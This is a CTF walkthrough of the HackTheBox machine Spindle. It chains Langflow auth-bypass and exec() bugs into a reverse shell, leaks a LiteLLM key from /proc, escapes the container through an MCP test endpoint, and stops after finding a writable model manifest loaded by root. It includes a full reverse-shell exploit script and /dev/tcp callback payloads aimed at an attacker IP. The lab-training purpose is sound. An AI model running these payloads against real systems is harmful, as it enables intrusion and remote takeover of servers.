---
layout: writeup-layout.njk
title: "HTB Machine: Spindle — Full Walkthrough"
icon: "/img/spindle/spindle.webp"
date: 2026-12-05
category: BOOT2ROOT
tags: ["writeups", "htb", "boot2root", "linux", "langflow", "container", "escape", "litellm", "loader"]
tldr: "Langflow 1.10.0 chains two bugs (CVE-2026-9198) into unauthenticated RCE. A leaked LiteLLM master key then lets us escape the container through CVE-2026-42271, and a writable ML-model manifest lets us get a malicious shared library loaded as root for the final privesc."
description: "A complete walkthrough of HackTheBox's Spindle (Linux, Easy): chaining two Langflow CVEs for pre-auth RCE, pivoting through a leaked LiteLLM key to break out of the container via CVE-2026-42271, and escalating to root through an insecure native-library loader in Spindle's custom model service."
---

| Field | Detail |
|---|---|
| **Author** | r3yshellz |
| **Platform / Difficulty** | HackTheBox Machine — Easy (585 xp) — Linux |
| **Machine Author** | OiQ |
| **Core Techniques** | Chained unauthenticated RCE (CVE-2026-9198) · Secrets leaking through process environment · Container escape via command injection (CVE-2026-42271) · Privilege escalation via insecure native-library loading |

### Attack Chain Overview

```mermaid
graph LR
A["Recon: nmap + vhost\nspindle.htb"] --> B["Langflow 1.10.0\nexposed on :80"]
B --> C["CVE-2026-9198 chain:\nauto_login JWT bypass\n+ validate/code RCE"]
C --> D["Shell as 'user'\ninside Langflow container"]
D --> E["Leak LiteLLM master key\nfrom PID 1 environ"]
E --> F["CVE-2026-42271:\nLiteLLM mcp-rest RCE\non the Docker host"]
F --> G["Shell as 'litellm'\non host + user.txt"]
G --> H["Writable ML model\nmanifest.json"]
H --> I["Malicious .so loaded\nas root via custom_ops"]
I --> J["root shell + root.txt"]
```

### <svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M4 6h16M4 12h12M4 18h16"/></svg> Simple Explanation

Think of Spindle as a little tech company that built its own AI chatbot stack in-house. The front door (a tool called **Langflow**) has a "demo mode" switch that was accidentally left on — it hands out an admin badge to anyone who asks, and then lets that badge-holder type commands straight into the building's intercom system. Once inside, we find a sticky note taped to a server (an API key for another internal tool, **LiteLLM**) that was never meant to leave the room — and that tool has its *own* door that quietly runs whatever errand you ask it to run, including errands that step outside the building entirely. From there, we find a shelf (a model folder) that anyone can restock, and the warehouse robot (a root-owned service) blindly loads whatever's on that shelf without checking what it actually is — so we leave it a "package" that opens a door for us the moment it's picked up.

---

## 1. Challenge Description

**Machine Information**

Spindle is an Easy-difficulty Linux machine built around a self-hosted AI stack (Langflow + LiteLLM). There's no attached challenge file and no starting credentials — just an IP address, true to a real-world, black-box pentest simulation.

**Initial access info:**

| Component | Detail |
|---|---|
| Target | `10.129.66.39` (Spindle, HTB) |
| Initial Information | None — no credentials, no hints, no files; IP address only |
| Note | No challenge files were provided — just the target above, typical of a real-world pentest simulation |

## 2. Concepts You Need to Understand

- **JWT (JSON Web Token) & "auto-login" demo flags:** A JWT is a signed token that proves "I already logged in" without sending a password on every request. Some apps ship a developer convenience flag that hands out a *valid, already-signed* token to anyone who asks — great for a demo on your laptop, catastrophic if that flag ships to a production server anyone on the internet can reach.
- **Unsandboxed `exec()` in a "validator" endpoint:** An endpoint whose job is supposed to be "check if this code is syntactically valid" sometimes does that by *actually running* the code to see if it throws an error. That's the difference between a spell-checker and a teleprompter that reads your script out loud — one is safe, the other does exactly what you typed.
- **MCP (Model Context Protocol) servers:** MCP is a standard that lets an AI tool spawn and talk to small helper programs (a "server") over stdio or HTTP, each described by a `command`, its `args`, and `env`. If an API lets you *define* that command remotely with no restriction, you've effectively been handed a remote process-launcher.
- **Container vs. host boundary, and `/proc` leakage:** A Docker container is meant to be a sealed box, but `/proc` inside it can still reveal environment variables of processes — including secrets a parent process was started with — and a container frequently talks to services on the Docker bridge gateway (`172.17.0.1`) that actually live on the host.
- **`dlopen()` and constructor functions:** When native code (a `.so` shared library) is loaded at runtime via `dlopen()`, any function marked `__attribute__((constructor))` runs automatically the instant the library is loaded — before any of the loading program's own logic gets a say. If a privileged process loads an attacker-controlled `.so`, the constructor runs with that process's privileges.
- **SUID bit & the `nosuid` mount option:** Setting the SUID bit (`chmod 4755`) on a binary normally makes it run as its owner (e.g., root) no matter who executes it. The Linux kernel ignores that bit entirely for any filesystem mounted `nosuid` — a very common hardening default for `/tmp` — which is exactly the trap this box sets.

## 3. Reconstructing the Thought Process (Recon & Analysis)

**What I saw first:** A plain `nmap` sweep showed only two open ports — SSH and a web app behind nginx with a virtual-host redirect, pointing at a single `spindle.htb` hostname.

**Initial hypothesis:** On an Easy Linux box with exactly one web app and one SSH port, the web app is almost always the foothold, and SSH is the *destination* once we have credentials — not something to attack directly.

**Why that hypothesis made sense:** Two open ports with no other services is a classic "one way in" layout, and modern OpenSSH builds on Ubuntu rarely have a practical pre-auth exploit, whereas custom web apps very often do.

#### Step 1 — Reconnaissance

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><circle cx="12" cy="12" r="8"/><circle cx="12" cy="12" r="3"/></svg> Goal:** Map out the network surface of the target.

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M4 17l6-6-6-6M12 19h8"/></svg> Action:**

> This is an Easy-rated machine, so I ran a fast scan first on the assumption that no firewall was filtering ports.

```bash
$ sudo nmap -A -T4 <TARGET-IP>
```
- A faster scan with service/version/OS detection in one pass.

```bash
$ echo '<TARGET-IP> spindle.htb' | sudo tee -a /etc/hosts
$ ping -c 4 spindle.htb
PING spindle.htb (10.129.66.39) 56(84) bytes of data.
64 bytes from spindle.htb (10.129.66.39): icmp_seq=1 ttl=63 time=22.7 ms
64 bytes from spindle.htb (10.129.66.39): icmp_seq=2 ttl=63 time=22.2 ms
64 bytes from spindle.htb (10.129.66.39): icmp_seq=3 ttl=63 time=21.9 ms
64 bytes from spindle.htb (10.129.66.39): icmp_seq=4 ttl=63 time=22.1 ms

--- spindle.htb ping statistics ---
4 packets transmitted, 4 received, 0% packet loss, time 3006ms
rtt min/avg/max/mdev = 21.928/22.224/22.693/0.290 ms
```
- Registers the hostname locally and confirms it actually resolves and responds.

> Opened the web interface at `http://spindle.htb`.

![Web Interface](/img/spindle/img1.webp)
- Just getting a feel for the app and whatever is running behind it.

> A quick search confirmed the running Langflow version is affected by **CVE-2026-9198** — CVSS 9.8 Critical, unauthenticated RCE, affecting Langflow OSS 1.0.0 through 1.10.0.

```bash
$ curl -s http://spindle.htb/api/v1/version
$ curl -s http://spindle.htb/health
```
- Confirms the app is up and gives a first look at version data before committing to an exploit path.

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M12 15V3m0 0l-4 4m4-4l4 4M4 17v2a2 2 0 002 2h12a2 2 0 002-2v-2"/></svg> Result:**

```bash
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-05 23:32 +0000
Nmap scan report for 10.129.66.39 (10.129.66.39)
Host is up (0.024s latency).
Not shown: 998 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 10.2p1 Ubuntu 2ubuntu3.8 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    nginx 1.28.3 (Ubuntu)
|_http-server-header: nginx/1.28.3 (Ubuntu)
|_http-title: Did not follow redirect to http://spindle.htb/
[...]
Network Distance: 2 hops
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Nmap done: 1 IP address (1 host up) scanned in 24.04 seconds
```
- Only two ports open: SSH (22) and a web app behind nginx (80). The likely chain: compromise the web app for an initial foothold, enumerate for credentials, then move to SSH if needed.
- Found the vhost `spindle.htb`, added it to `/etc/hosts`.

> **Insight:** Before committing to the web app, it's worth a sanity check on the two services sitting behind those version banners — ruling a path out explicitly is faster than discovering it's a dead end halfway through.
>
> - **OpenSSH 10.2p1 (Ubuntu):** `regreSSHion` (CVE-2024-6387), the well-known pre-auth RCE, only affects OpenSSH 8.5p1–9.7p1 — 10.2p1 is well outside that range and already patched. A separate, more recent bug — a password-authentication bypass on `musl libc` builds without PAM, affecting OpenSSH below 10.6p2 — does exist, but it explicitly requires a `musl`/no-PAM build (e.g. Alpine). This target is Ubuntu, i.e. glibc + PAM, so that bug doesn't apply either. **Conclusion:** SSH here has no practical pre-auth exploit — it's the end goal (log in with harvested credentials), not an attack surface.
> - **nginx 1.28.3 (Ubuntu):** Interesting timing — a family of nginx memory-corruption bugs nicknamed "nginx2root" was disclosed in November 2026, and the HTTP/2 flow-control flaw in that set has an affected range going all the way back to nginx 1.9.5, which technically includes 1.28.3. However, three things rule it out as the intended path here: (1) Ubuntu shipped a backported fix for this exact flaw on this exact Ubuntu release shortly before this engagement, and a version banner alone can't prove whether that backport is present; (2) exploitation requires HTTP/2 to be enabled on a *plaintext* listener, which is rarely turned on; and (3) exploiting memory corruption for RCE is high-effort, low-reliability, and noisy — a poor trade against a web app vulnerability that's a couple of HTTP requests away. The ROI heavily favors the application layer.

> Back to the web app:

![Web Interface](/img/spindle/img1.webp)
![Service Version](/img/spindle/img2.webp)
- The interface identifies the running service as **Langflow** — an open-source, low-code/no-code tool for building AI agents, workflows, and LLM-backed applications through a visual drag-and-drop interface.
- The profile menu shows the running Langflow version is **1.10.0** (the latest release at the time).

```text
{"version":"1.10.0","main_version":"1.10.0","package":"Langflow"}
{"status":"ok"}
```
- Confirmed: this version is within the vulnerable range.

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><rect x="7" y="7" width="10" height="10" rx="2"/><path d="M9 2v5M15 2v5M9 17v5M15 17v5M2 9h5M2 15h5M17 9h5M17 15h5"/></svg> Interpretation:**

The network scan leaves two open ports: SSH (22) and a web app (80). The likely chain is clear — compromise the web app to get RCE, enumerate for credentials, then use SSH only once we have something to log in with. The web interface confirms the running service is **Langflow 1.10.0**, which is publicly documented as vulnerable to **CVE-2026-9198**.

## 4. Exploitation Process

#### Step 2 — PoC for CVE-2026-9198 & Exploitation

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><circle cx="12" cy="12" r="8"/><circle cx="12" cy="12" r="3"/></svg> Goal:** Prove the Langflow instance is actually exploitable, then turn that into a shell.

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M4 17l6-6-6-6M12 19h8"/></svg> Action:**

> CVE-2026-9198 is a *chain* of two individually-tracked bugs:
> - **CVE-2026-9103** — `GET /api/v1/auto_login`: a "demo mode" feature. When `LANGFLOW_AUTO_LOGIN=true` is set, this endpoint hands a **superuser JWT** to anyone who requests it — no password, no cookie, no prior auth of any kind.
> - **CVE-2026-8481** — `POST /api/v1/validate/code`: a "check my Python syntax" endpoint that doesn't just parse the code — it actually runs it via `exec()` with no sandbox, and never checks whether the caller's token has the privilege to do that.

```bash
$ curl -s http://spindle.htb/api/v1/auto_login | jq
$ TOKEN=$(curl -s http://spindle.htb/api/v1/auto_login | jq -r .access_token)
```
- Pull the free superuser JWT and stash it in a shell variable for the rest of the PoC.

```bash
$ curl -s http://spindle.htb/api/v1/users/whoami \
  -H "Authorization: Bearer $TOKEN" | jq '{username, is_superuser}'

$ curl -s -o /dev/null -w "%{http_code}\n" \
  "http://spindle.htb/api/v1/users/?limit=1" \
  -H "Authorization: Bearer $TOKEN"
```
- Validate the token's privilege level before firing a real payload. Professional exploit modules run exactly these two checks before any payload: `whoami` should report `is_superuser: true`, and the superuser-only user-listing endpoint should return `200` rather than `403`. Two green lights before we proceed.

```bash
$ curl -s http://spindle.htb/api/v1/validate/code \
  -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
  --data @- <<'EOF' | jq
{"code":"def _v(a=exec(\"raise Exception(1337*7331)\")):\n    pass"}
EOF
```
- Canary: prove `exec()` runs *without* touching the OS yet.

```bash
$ curl -s http://spindle.htb/api/v1/validate/code \
  -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
  --data @- <<'EOF' | jq
{"code":"def _v(a=exec(\"raise Exception(__import__('subprocess').check_output(['id'],text=True))\")):\n    pass"}
EOF
```
- Controlled OS command execution: run `id`.

```python
#!/usr/bin/env python3
# lf_shell.py — reverse shell trigger for CVE-2026-9198 (HTB Spindle, authorized lab)
import argparse, base64, requests

ap = argparse.ArgumentParser()
ap.add_argument("--lhost", required=True, help="your tun0 IP (10.10.14.x)")
ap.add_argument("--lport", default="4444")
ap.add_argument("--url", default="http://spindle.htb")
a = ap.parse_args()

s = requests.Session()
tok = s.get(f"{a.url}/api/v1/auto_login", timeout=15).json()["access_token"]
s.headers.update({"Authorization": f"Bearer {tok}"})

# dash (/bin/sh) doesn't support /dev/tcp -> wrap with bash -c
cmd = f'bash -c "bash -i >& /dev/tcp/{a.lhost}/{a.lport} 0>&1"'
b64 = base64.b64encode(cmd.encode()).decode()   # base64 sidesteps all the quoting hell

inner = (
    "import subprocess,base64;"
    f"subprocess.Popen(base64.b64decode('{b64}').decode(),shell=True,"
    "start_new_session=True,stdin=subprocess.DEVNULL,"
    "stdout=subprocess.DEVNULL,stderr=subprocess.DEVNULL);"
    f"raise Exception('[+] reverse shell payload sent to {a.lhost}:{a.lport}')"
)
code = f"def _v(a=exec({inner!r})):\n    pass"

r = s.post(f"{a.url}/api/v1/validate/code", json={"code": code}, timeout=30)
try:
    print("".join(r.json().get("function", {}).get("errors", [])) or r.text)
except Exception:
    print(r.status_code, r.text)
```
- Automates the whole chain for a clean, repeatable reverse shell.

```bash
$ rlwrap nc -lvnp 4444
```
- Listener up on a second terminal.

```bash
$ python3 lf_shell.py --lhost <ATTACKER-IP> --lport 4444
```
- Fire it.

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
Ctrl+Z
stty raw -echo; fg
# press Enter twice
export TERM=xterm SHELL=/bin/bash
```
- Stabilize the shell.

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M12 15V3m0 0l-4 4m4-4l4 4M4 17v2a2 2 0 002 2h12a2 2 0 002-2v-2"/></svg> Result:**

```text
{
  "access_token": "<redacted>",
  "refresh_token": null,
  "token_type": "bearer"
}

{
  "username": "langflow",
  "is_superuser": true
}

{
  "imports": { "errors": [] },
  "function": { "errors": ["9801547"] }
}

{
  "imports": { "errors": [] },
  "function": { "errors": ["uid=1000(user) gid=0(root) groups=0(root)\n"] }
}
```
- The output confirms the whole chain: (1) a free token from `auto_login`, (2) that token carries `is_superuser: true`, (3) our Python runs inside `validate/code`, (4) real OS commands execute (`id` → `uid=1000(user) gid=0(root)`).

```text
[+] reverse shell payload sent to <ATTACKER-IP>:4444

listening on [any] 4444 ...
connect to [10.10.15.134] from (UNKNOWN) [10.129.66.39] 50018
bash: cannot set terminal process group (169): Inappropriate ioctl for device
bash: no job control in this shell
user@952f7dc9f296:/app$ whoami
user
```
- Shell caught after firing the payload script.

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><rect x="7" y="7" width="10" height="10" rx="2"/><path d="M9 2v5M15 2v5M9 17v5M15 17v5M2 9h5M2 15h5M17 9h5M17 15h5"/></svg> Interpretation:**

Exploitation of Spindle centers on Langflow, which chains two CVEs into unauthenticated RCE. It starts with **CVE-2026-9103**: `GET /api/v1/auto_login` hands back a superuser JWT the moment `LANGFLOW_AUTO_LOGIN=true` is set — no credentials, cookies, or passwords required, so an attacker only needs to lift the `access_token` from the response. Before firing anything destructive, that bypass token is verified through two checks — `whoami` returning `is_superuser: true`, and `GET /users/?limit=1` returning `200` — confirming the token is genuinely privileged rather than anonymous (which would bounce off a `403`).

With privilege confirmed, the attack moves to **CVE-2026-8481** on `POST /api/v1/validate/code`, which is supposed to only check Python syntax but instead executes it via `exec()` with no sandbox and no further privilege check. Validation happens in stages: first a canary, `exec("raise Exception(1337*7331)")`, proving code execution works and returning `9801547`; then a controlled OS command via `subprocess.check_output(['id'])`, returning `uid=1000(user) gid=0(root) groups=0(root)` and proving real OS-level execution. The final stage is automated by `lf_shell.py`, which chains the whole thing end to end — pulling the token from `auto_login`, base64-encoding a reverse-shell payload (`bash -i >& /dev/tcp/...`), and injecting it via `exec()` into the validate endpoint — while an `nc` listener on the attacker side catches the callback and lands a shell as `user@952f7dc9f296:/app`. The root cause is the combination of a demo-mode feature left active in a production-like deployment and a code-validation endpoint that actually executes user input — the result is unauthenticated remote code execution, achieved by chaining two CVEs, with base64 encoding to dodge shell-quoting issues and `start_new_session`/redirected stdio to keep the shell alive and stable.

#### Step 3 — Post-Exploitation Enumeration

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><circle cx="12" cy="12" r="8"/><circle cx="12" cy="12" r="3"/></svg> Goal:** Map out the environment from inside the container and look for a path to escalate further.

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M4 17l6-6-6-6M12 19h8"/></svg> Action:**

> Digging around to find an escalation path.

```bash
user@952f7dc9f296:/$ python3 - <<'EOF'
import urllib.request, os
base = "http://172.17.0.1:4000"
key  = os.environ.get("OPENAI_API_KEY", "")
def get(path, auth=False):
    r = urllib.request.Request(base + path)
    if auth: r.add_header("Authorization", "Bearer " + key)
    try:
        with urllib.request.urlopen(r, timeout=5) as x:
            print(f"\n[{x.status}] {path}\n{x.read()[:400].decode(errors='replace')}")
    except Exception as e:
        print(f"\n[ERR] {path} -> {e}")
get("/health/liveliness")          # unauthenticated: proof of life
get("/health/readiness")           # usually leaks the service version
get("/v1/models", True)            # was our key accepted?
get("/key/info", True)             # is this a MASTER/ADMIN key?
EOF
```
- Also worth noting: `ps` and `ss` weren't available in this minimal container image, so this whole enumeration phase leans on `/proc` directly instead of the usual tools.

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M12 15V3m0 0l-4 4m4-4l4 4M4 17v2a2 2 0 002 2h12a2 2 0 002-2v-2"/></svg> Result:**

```text
[200] /health/liveliness
"I'm alive!"

[200] /health/readiness
{"status":"healthy","db":"Not connected","cache":null,"litellm_version":"1.83.3", ...}

[200] /v1/models
{"data":[{"id":"internal-knowledge","object":"model","created":1677610602,"owned_by":"openai"}],"object":"list"}

[ERR] /key/info -> HTTP Error 500: Internal Server Error
```
- `/proc/1/environ` also leaked `OPENAI_API_BASE=http://172.17.0.1:4000/v1` and `OPENAI_API_KEY=sk-fba04132aa321ee4ad92ede1cdbeda54009a90cc3f71c872` — a **LiteLLM** gateway running on the Docker bridge gateway, reachable from inside this container.

Three facts, stitched into one deduction from that output:

1. **Version 1.83.3 falls inside the vulnerable range for CVE-2026-42271 (1.74.2–1.83.6, fixed in 1.83.7).** The bug: `POST /mcp-rest/test/connection` and `POST /mcp-rest/test/tools/list` accept a full MCP server definition (`command`, `args`, `env`) and spawn that command as a subprocess on the proxy host — with no sandbox. It's not "code execution as a bug," it's a feature that accepts raw commands. Perfect for us.
2. **Our leaked key is the MASTER key.** `db: "Not connected"` means there's no database-backed per-user key, so the only key that can authenticate at all is the master key baked into the config. `/v1/models` accepting our key confirms that — and the `/key/info` 500 error is consistent with "no DB to look it up in." (CVE-2026-42271 normally requires a valid API key; a separate Starlette Host-header bug can bypass that requirement entirely — we don't need it, since we already have the key. The authenticated path is cleaner and blends in better.)
3. **LiteLLM runs on the HOST, not in another container.** A quick neighbor sweep of the Docker bridge only found `172.17.0.1` (the host) serving ports 22/80/4000; `.3` and `.4` were down. So: RCE in LiteLLM lands directly on the host — exactly where `user.txt` and `root.txt` live. This is our escape vector.

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><rect x="7" y="7" width="10" height="10" rx="2"/><path d="M9 2v5M15 2v5M9 17v5M15 17v5M2 9h5M2 15h5M17 9h5M17 15h5"/></svg> Interpretation:**

With a shell as `user` (uid 1000) inside the Langflow container, enumeration focuses on mapping the environment and looking for an escalation path. A `.dockerenv` file confirms we're in a container, with `/app` holding `.venv`, `data`, and `langflow`, while `/home` is empty and `/root` is inaccessible. `ps`/`ss` aren't available in the minimal image, so `/proc` is read directly instead. `/proc/self/status` shows `CapEff: 0000000000000000` and `CAP_SYS_ADMIN: False` — no extra capabilities, not a privileged container, so capability- or device-based escapes are closed. No `docker.sock` or host devices show up under `/dev` or `/proc/partitions` either. `/proc/mounts`, though, leaks something useful: `langflow.db`, `__main__.py`, and config files are bind-mounted in from the host (`/dev/mapper/ubuntu--vg-ubuntu--lv`) — a shared volume between host and container.

Enumerating `/app/data` turns up a Langflow cache including a `secret_key` (43 bytes, mode 600) and a ~7 MB `snapshot.json`, but a hunt for `.env`, `id_rsa`, or `id_ed25519` comes up empty, and reading the SQLite DB directly doesn't yield credentials either; `/etc/shadow`'s metadata is visible (the `shadow` group) but not its contents. The real find comes from **PID 1's environment** (`/proc/1/environ`): `OPENAI_API_BASE=http://172.17.0.1:4000/v1` and a live `OPENAI_API_KEY`, proving there's an LLM gateway on the host reachable from inside the container. `/proc/*/cmdline` confirms Langflow is running with four workers on port 7860 (and that our own reverse-shell process is still alive), and `/proc/net/tcp` shows only port 7860 listening inside the container.

A final network sweep of the Docker gateway (`172.17.0.1`) finds ports 22, 80, and 4000 open. Port 4000 answers as **LiteLLM 1.83.3** (`/health/liveliness` → `"I'm alive!"`) — and critically, the leaked `OPENAI_API_KEY` is **accepted** by `/v1/models` (HTTP 200, returning an `internal-knowledge` model), even though `/key/info` errors out. In short: the container itself has no extra privileges and no `docker.sock`, so a direct escape isn't possible — but a **credential leak** (a live LiteLLM API key, pulled straight from a process's environment) gives us a valid, working key into a host-side service, along with open SSH and HTTP ports on the host as the next phase's targets.

#### Step 4 — Escaping the Container via CVE-2026-42271

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><circle cx="12" cy="12" r="8"/><circle cx="12" cy="12" r="3"/></svg> Goal:** Escape the container and get RCE on the host via a reverse shell.

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M4 17l6-6-6-6M12 19h8"/></svg> Action:**

> PoC to confirm the exploit actually works.

```bash
user@952f7dc9f296:/$ python3 - <<'EOF'
import urllib.request, urllib.error, os, json
r = urllib.request.Request("http://172.17.0.1:4000/mcp-rest/test/connection",
    data=json.dumps({}).encode(), method="POST")
r.add_header("Authorization", "Bearer " + os.environ["OPENAI_API_KEY"])
r.add_header("Content-Type", "application/json")
try: print(urllib.request.urlopen(r, timeout=10).read().decode())
except urllib.error.HTTPError as e: print(e.code, e.read().decode())
EOF
```
- Send an empty JSON body and let FastAPI's own validation tell us which fields are required — a `422` with a "field required" list is effectively free API documentation.

```bash
$ nc -lvnp 4445
```
- Listener up to catch the canary.

```bash
user@952f7dc9f296:/$ python3 - <<'EOF'
import urllib.request, urllib.error, os, json
body = {   # field names taken from the earlier 422 response
  "server_name": "poc",
  "transport": "stdio",
  "command": "bash",
  "args": ["-c", "id > /dev/tcp/10.10.15.134/4445"],
  "env": {}
}
r = urllib.request.Request("http://172.17.0.1:4000/mcp-rest/test/connection",
    data=json.dumps(body).encode(), method="POST")
r.add_header("Authorization", "Bearer " + os.environ["OPENAI_API_KEY"])
r.add_header("Content-Type", "application/json")
try: print(urllib.request.urlopen(r, timeout=15).read().decode()[:500])
except urllib.error.HTTPError as e: print(e.code, e.read().decode()[:500])
EOF
```
- The test-connection endpoint doesn't necessarily echo back stdout, so instead of reading the API response, the command's output is redirected straight to our `nc` listener via `/dev/tcp`.

```bash
python3 - <<'EOF'
import urllib.request, urllib.error, os, json
body = {
  "server_name": "poc",
  "transport": "stdio",
  "command": "bash",
  "args": ["-c", "bash -i >& /dev/tcp/10.10.15.134/4446 0>&1"],
  "env": {}
}
r = urllib.request.Request("http://172.17.0.1:4000/mcp-rest/test/connection",
    data=json.dumps(body).encode(), method="POST")
r.add_header("Authorization", "Bearer " + os.environ["OPENAI_API_KEY"])
r.add_header("Content-Type", "application/json")
try: print(urllib.request.urlopen(r, timeout=15).read().decode()[:500])
except urllib.error.HTTPError as e: print(e.code, e.read().decode()[:500])
EOF
```
- Listener up on the host-facing side first, then fire the actual reverse shell.

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
Ctrl+Z
stty raw -echo; fg
# press Enter twice
export TERM=xterm SHELL=/bin/bash
```
- Stabilize the shell, again.

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M12 15V3m0 0l-4 4m4-4l4 4M4 17v2a2 2 0 002 2h12a2 2 0 002-2v-2"/></svg> Result:**

```text
{"status":"error","error":true,"message":"Failed to connect to MCP server. Check proxy logs for details."}

$ nc -lvnp 4445
listening on [any] 4445 ...
connect to [10.10.15.134] from (UNKNOWN) [10.129.66.39] 45902
uid=1001(litellm) gid=1001(litellm) groups=1001(litellm)
```
- The API itself reports an error, but the command still ran — the connection attempt fails, yet the subprocess it spawns along the way executes anyway.

```text
$ rlwrap nc -lvnp 4446
listening on [any] 4446 ...
connect to [10.10.15.134] from (UNKNOWN) [10.129.66.39] 33638
litellm@spindle:/opt/litellm$ whoami
litellm
litellm@spindle:/opt/litellm$ ls -la /home
total 16
drwxr-xr-x  4 root    root    4096 Oct 18 16:22 .
drwxr-x---  4 litellm litellm 4096 Dec  1 13:17 litellm
drwxr-x---  4 spindle spindle 4096 Dec  1 13:17 spindle
litellm@spindle:/opt/litellm$ cd /home/litellm && cat user.txt
<redacted>
```
- A reverse shell as `litellm`, on a host called `spindle` — and `user.txt` is sitting right there.

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><rect x="7" y="7" width="10" height="10" rx="2"/><path d="M9 2v5M15 2v5M9 17v5M15 17v5M2 9h5M2 15h5M17 9h5M17 15h5"/></svg> Interpretation:**

With the LiteLLM service and a valid API key confirmed, the next phase exploits **CVE-2026-42271** to break out of the container. An empty JSON body sent to `/mcp-rest/test/connection` with the leaked Bearer token returns a `422` listing required fields — a probing technique that turns an error message into API documentation. Once the schema is known (`server_name`, `transport`, `command`, `args`, `env`), a test payload of `bash -c "id > /dev/tcp/10.10.15.134/4445"` is sent with an `nc` listener on port 4445. Even though the API itself reports "Failed to connect to MCP server," the callback still lands with `uid=1001(litellm) gid=1001(litellm)` — proof the `command` field is genuinely executed on the host, not inside the container. The payload is swapped for a full reverse shell, caught on port 4446 as `litellm@spindle:/opt/litellm`, with the hostname `spindle` confirming we've landed on the host rather than the `952f7dc9f296` container. After stabilizing the shell, `/home/litellm` turns out readable and contains `user.txt` (`-rw-r----- root:litellm`) — the first flag. End to end: a leaked LiteLLM API key, combined with an MCP "test connection" feature that executes arbitrary commands, escalates a container-bound RCE into a full shell on the Spindle host as `litellm`.

#### Step 5 — Privilege Escalation: Finding the Path

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><circle cx="12" cy="12" r="8"/><circle cx="12" cy="12" r="3"/></svg> Goal:** Find a route from `litellm` to `root`.

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M4 17l6-6-6-6M12 19h8"/></svg> Action:**

```bash
litellm@spindle:~$ ps aux
```
- See what's actually running service on the box as root.

```bash
litellm@spindle:~$ cat /opt/spindle/model-loader/load-model.sh
litellm@spindle:~$ cat /opt/spindle/model-loader/load_model.py
litellm@spindle:~$ sed -n '1,200p' /opt/spindle/model-loader/model_server.py

litellm@spindle:~$ ls -la /var/lib/spindle/ /var/lib/spindle/models/ /var/lib/spindle/models/current/
litellm@spindle:~$ cat /var/lib/spindle/models/current/manifest.json

litellm@spindle:~$ [ -w /var/lib/spindle/models/current/manifest.json ] && echo "FILE WRITABLE" || echo "file NO"
litellm@spindle:~$ [ -w /var/lib/spindle/models/current ] && echo "DIR WRITABLE" || echo "dir NO"
```
- Read the loader and check who can actually write to what it loads.

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M12 15V3m0 0l-4 4m4-4l4 4M4 17v2a2 2 0 002 2h12a2 2 0 002-2v-2"/></svg> Result:**

```text
[...]
root        1954  0.0  0.5 172800 29760 ?        S    Dec05   0:12 /opt/sysmon/s...
root        1347  0.0  8.4 1172916 462472 ?      Ssl  Dec05   0:12 /opt/spindle/...
```
- `sysmon` — a custom "system monitor," running as **root**. A root-owned monitoring daemon is privesc vector #1: it often reads config/plugin/script content from a location we can write to, or runs commands based on input we can influence.
- The `spindle` app itself also runs as **root**. Same logic: a custom app running as root is only as safe as the input it trusts.

```text
spindle-model-server.service → User=root
ExecStart=.../python3 /opt/spindle/model-loader/model_server.py
```
- A systemd service running as root.

```text
spindle-model-watcher.path:
  PathChanged=/var/lib/spindle/models/current/manifest.json
  → triggers spindle-model-loader.service
  → ExecStart=/bin/systemctl restart spindle-model-server.service   (ROOT!)
```
- A file-change watcher that automatically restarts the root service — triggered by a file we might be able to write to.

- The server **loads a model from the manifest** — there's a `load-model.sh` (a shell script!), `load_model.py`, and a venv containing `huggingface_hub`, `numpy`, and `onnxruntime` (an ML model loader).

```python
for relative in manifest.get("custom_ops", []):
    library = (PACKAGE / relative).resolve()
    if not inside(library):
        raise SystemExit("custom op path escapes package")
    opts.register_custom_ops_library(str(library))   # <-- the actual hole
```
- `register_custom_ops_library()` calls `dlopen()` on whatever `.so` path it's handed. The moment a shared library is loaded, any function tagged `__attribute__((constructor))` runs automatically — before any validation happens. Because this process runs as root, code in that constructor runs as root too. This isn't a pickle-deserialization guessing game — native library loading is guaranteed code execution.
- The "protection" doesn't actually help: `inside()` only checks that the resolved path stays *inside* `/var/lib/spindle/models/current` — it stops path traversal out of the package, not a malicious file placed legitimately inside it.

```text
litellm@spindle:~$ [ -w /var/lib/spindle/models/current/manifest.json ] && echo "FILE WRITABLE" || echo "file NO"
[ -w /var/lib/spindle/models/current ] && echo "DIR WRITABLE" || echo "dir NO"
FILE WRITABLE
litellm@spindle:~$ [ -w /var/lib/spindle/models/current ] && echo "DIR WRITABLE" || echo "dir NO"
DIR WRITABLE
```
